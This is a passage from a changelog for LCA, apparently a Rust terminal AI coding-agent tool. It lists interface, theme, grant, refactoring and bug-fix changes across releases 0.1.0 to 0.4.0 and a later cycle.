- **Streaming-tolerant markdown.** Tables wait for an intact separator row, partial pipes render as text, unpaired inline markers stay literal, and the code-block border caps at the content width (FR-UI-7/8).
- **Cycle 4: the full theme vocabulary (S5).** The ~50 pi theme roles replaced three hard-coded palettes behind the same accessors; `ui.theme` takes `auto`, a built-in (`dark`/`light`/`plain`), or a custom theme file at `<config>/lca/themes/<name>.toml` (`<name>.light.toml` / `<name>.dark.toml` for a scheme pair). A file overlays only the roles it names, resolves a `vars` table, and accepts `#rrggbb`, a bare 256-color index, or `""`; an invalid file keeps the last-good palette and says why, and `/theme` lists custom themes with the active one marked.
- **Cycle 4: the grants view (S8).** `/grants` shows the project's grants in the store's own granularity: the install-consent group (extension enablement and the approved proposal set, whose revoke path is `lca ext disable <name>`) and the ad hoc group (shell/file patterns and `net` grants, revocable in place). `/settings` points at it.

### Changed

- **Cycle 4: the god files are gone (S1/S2/S3).** `lca-cli/src/tui.rs` (1,697 lines, a ~1,000-line `run`) is a composition root (`tui/` with `run` orchestration, options/commands, hooks, login, runner, display); `lca-core/src/lib.rs` (1,579) is `assemble`/`compact`/`turn`/`lib`. No file in the workspace is over 1,200 lines, the panic lints run workspace-wide, and every lock helper is poison-tolerant.
- **Cycle 4: custom themes are TOML**, the project's one configuration format (ADR-0036 addendum).

### Changed

- **The interface runs on the ported pi widget stack.** `lca-ui`'s `Chat` owns the engine's `Editor`, transcript, footer, and theme; the completion menu is live (commands, arguments, file paths); modals composite over the viewport. `crossterm` and the interim key-event bridge are gone from `lca-ui`.
- **`lca-tui` files are split under the 1,200-line ceiling** (`engine/text/{ansi,osc8}.rs`, `engine/keys/{legacy,kitty}.rs`); the keybindings global singleton is deleted and byte-slice indexing can no longer panic.
- **Cycle 3: the transcript collapses by default.** Tool cards are one line with per-tool arguments (Ctrl+O expands); thinking runs hide behind one dim line (Ctrl+T expands) (R8).
- **Cycle 3: the editor gained sticky-column motion and jump mode** (Ctrl+]/Ctrl+Alt+]) (R7).
- **Cycle 3: dead code out.** The unused `RenderScheduler` is deleted; `SteerQueue` carries an in-code justification; `lca-tui`/`lca-ui` warn on non-test `unwrap`/`expect`/`panic` (R12/R13/R17).

### Fixed

- **Cycle 3: cancelling the permission auto-approve countdown** kept the modal but dropped its responder, so a later Allow/Deny was a no-op (R11).
- **Cycle 4: the overlay and code-block frames** drew a left-only border (no top-right or bottom-right corner); both are full frames now.
- **Cycle 4: link URLs vanished under tmux** because OSC 8 was always emitted; the interface now follows the terminal's hyperlink capability and falls back to `text (url)`.
- **Cycle 4: the context-use meter** never showed because its cells were never populated.
- **Cycle 4: three silent truncation casts** (the scroll offset past `u16::MAX`, image rows at `u32`, and the wait timeout's `u64 as i32`) now saturate explicitly.
- **Cycle 4: an empty-id model** from a provider that answered a model probe unparseably left the session with no model; it now falls back like an empty list does.

## [0.4.0] - 2026-09-27

The backlog release: the last four undriven journeys, a build gate for every
release target, and the code-quality cleanup. It carries **`abi 0.4`** - the
ABI label now tracks the product minor (ADR-0028's second annotation), and
`0.3.0 / abi 0.2` is the documented transition artifact.

### Added

- **A release-target build gate.** `scripts/release-targets-check.sh`, run
  by a new CI job, checks all six release targets compile on every push -
  the last surface (after the fuzz workspace and the wasm components) that
  nothing built until release time.

### Changed

- **The ABI label moves to 0.4.** The WIT packages, the first-party
  manifests, and `lca-ext-abi`'s `ABI_VERSION` all read 0.4. A component
  still declaring `abi = "0.2"` is refused at the manifest check with a
  message naming the accepted `0.3..=0.4` window, not at a link error.
- **The two god-files are modular.** `lca-ext-host/src/lib.rs` (was 2,706
  lines) and `lca-tools/src/capabilities.rs` (was 2,329) are split by
  concern; no file exceeds ~1,200 lines.
- **One mutex-lock helper per crate.** The 56 scattered `lock().expect()`
  sites call a single `lock<T: ?Sized>(&Mutex<T>)`; panic semantics are
  unchanged.
- **Typed errors at the remaining stringly seams:** `lca-provider`'s schema
  validator, `lca-cli`'s manifest and secret paths, and the `completion`
  capability's backend.

### Fixed

- **A data-only extension could never be updated.** Its version identity
  was the digest of an empty component, so a new skill pack compared equal
  to the old one and `ext update` answered "up to date" forever.
- **`ext disable` did not stop a skill pack.** The host-side skills merge
  read the install tree without consulting per-project enablement.

## [0.3.0] - 2026-09-26

The finish-it release: no new surface. Every feature the last two cycles
added got its face, and what driving found in the way got fixed.

### Added

- **The `/login` picker.** `/login` with no argument lists every enabled
  provider extension's login options - the presets, and always the host's
  own "Custom endpoint..." - in a scrolling list. Choosing a row runs that
  option's field list, one prompt at a time. A key is masked and never
  renders; a base URL or a model id shows as typed (ADR-0033).
- **`/login <provider>`** scopes the picker; **`/login <option-id>`** skips
  it, so the same journey is drivable from a script.
- **Named custom endpoints.** `<config>/provider-presets.toml` merges the
  user's own presets with the extension's (D1's override layer).
- **`GET /models` discovery.** After a login the provider extension queries
  the endpoint's model list; `/model` offers what comes back, and the
  preset's curated short list is the fallback when it cannot be reached
  (D2).

### Fixed

- **The picker had no presets at all.** The bundled native extension's
  `resources` source was never set, so `resource_read` found nothing and
  the 19 presets cycle 4 shipped were dead weight.
- **A picker with many choices truncated its last rows**, making
  "Custom endpoint..." unreachable. It now scrolls with the cursor in view
  and shows `[n/total]`.
- **A bare release build produced no `lca` binary** again: the workspace
  `default-members` fix did not reach every build line. Regression 18.
- **A forked session listed as `0 messages`**; a fork now counts its
  resolved history. Regression 16.
- **A compaction summary read as an untrusted user note.** It now carries
  the agent's own self-describing framing, so a resumed model reads its own
  memory. Regression 17.
- **The nightly fuzz workspace did not build.** Two fuzz targets had
  drifted from the API they fuzz - one would have false-crashed on any
  valid data-only package. All four build again, and a `cargo check` of the
  fuzz workspace now runs in CI so a parser change cannot break the nightly
  silently. Regression 19.
- The unknown-provider message names `lca ext enable` alongside
  `lca ext install`, so the state where the only provider is disabled is
  escapable. Regression 20.
- Exhausted retries say so; a burst of pasted input redraws once.

### Changed

- `/login`'s secret prompt is per-field: only a key is masked.

## [0.2.0] - 2026-09-26

The dogfood release: LCA was driven like a real developer for a full cycle,
and everything found in the way was fixed. Cycle 2's features, which had not
been released, are in here too.

### Added

- **Typed image content.** A message's content is a list of blocks
  (`text` or `image`); `/attach <path>` in the interface and `--attach <path>`
  headless stage an image, stored content-addressed and owner-only, and a
  vision-capable provider receives the bytes (ADR-0029).
- **`lca session gc <id>`**: delete attachments in a session's fork tree that
  no resolved record references.
- **`lca ext enable <name>` / `lca ext disable <name>`**: per-project
  enablement, which the loader already read but no command reached
  (FR-PROV-9).
- **`lca:ext` ABI 0.2.** The window is a single in-place development line;
  the re-freeze is a snapshot-and-relabel to 1.0 (ADR-0028 and its
  annotation).
- **A scheduled live-provider smoke** workflow, the only test that exercises
  an extension's HTTPS path against a real endpoint.

### Changed

- Cancellation reaches every blocking host wait: the OAuth callback and,
  new in this release, `net` requests and streaming body reads. A hung
  request returns within the NFR-21 window instead of waiting out its
  timeout.
- The interface renders a reasoning model's reasoning marked `∴` and set off
  from the answer, and names the tool and its argument in a finished tool
  call instead of the provider's opaque call id.
- A large paste arrives as one bracketed-paste event instead of one key event
  per character.
- The interface says it needs a terminal when run without one, instead of the
  opaque `os error 6`.

### Fixed

- **Extension `https` requests worked again.** The pinned-DNS connector left
  `enforce_http` set, so every `https` `net` request died before TLS with
  "invalid URL, scheme is not http".
- **Capability grants are keyed by the project, not the data directory.**
  A grant attached mid-session was invisible to the engine that had to honor
  it, and shell "allow always" patterns applied to every project.
- **Re-compaction no longer drops the previous summary**, so facts distilled
  early in a long session survive.
- **A corrupt session says so**: the interface kept the reader's truncation
  warning instead of showing a short transcript silently.
- **`lca resume` lists current message counts**, not a snapshot from session
  creation.
- **A non-SSE provider response is an error**, not a silent empty answer.
- A plain conversation no longer logs a false cache-boundary divergence every
  turn.
- `grep` accepts a file path (it failed with "Not a directory").
- The Windows credential file gets an explicit owner-only DACL.

## [0.1.3] - 2026-09-25

Runtime and UX fixes from hands-on testing.

### Fixed

- Extension manifests that declared the `command` world without exporting it
  made the host refuse the installed artifact; both providers ship no slash
  commands, so the world is gone and the components load.
- The interactive TUI could leave the terminal in raw mode on a panic; a
  restore guard plus panic hook always restore, and `ext install` answers
  with a single key.

### Added

- A real input cursor (Left/Right/Home/End/Delete), `/help`, `/exit`, and Tab
  completion that lists multiple matches.
- A Pi-inspired layout: no boxes, a flowing transcript, a single separator,
  a dim status line.

## [0.1.2] - 2026-09-25

- Fixes `lca --version` and the `session-start` record, which reported ABI
  0.1 from a stale constant; the ABI is sourced from the contract crate so it
  cannot drift.
- Publish assets are named from the manifest ABI line.

## [0.1.1] - 2026-09-25

- Post-audit patch: fixes the critical, high, medium, and low findings from a
  full code and test review, extends conformance coverage, and hardens
  traceability.

## [0.1.0] - 2026-09-25

- Phase 5 exit: reference extensions published as OCI artifacts
  (`ghcr.io/misaalanshori/lca/*`) and as a plain HTTPS zip, both installable
  with `lca ext install` (ADR-0010).
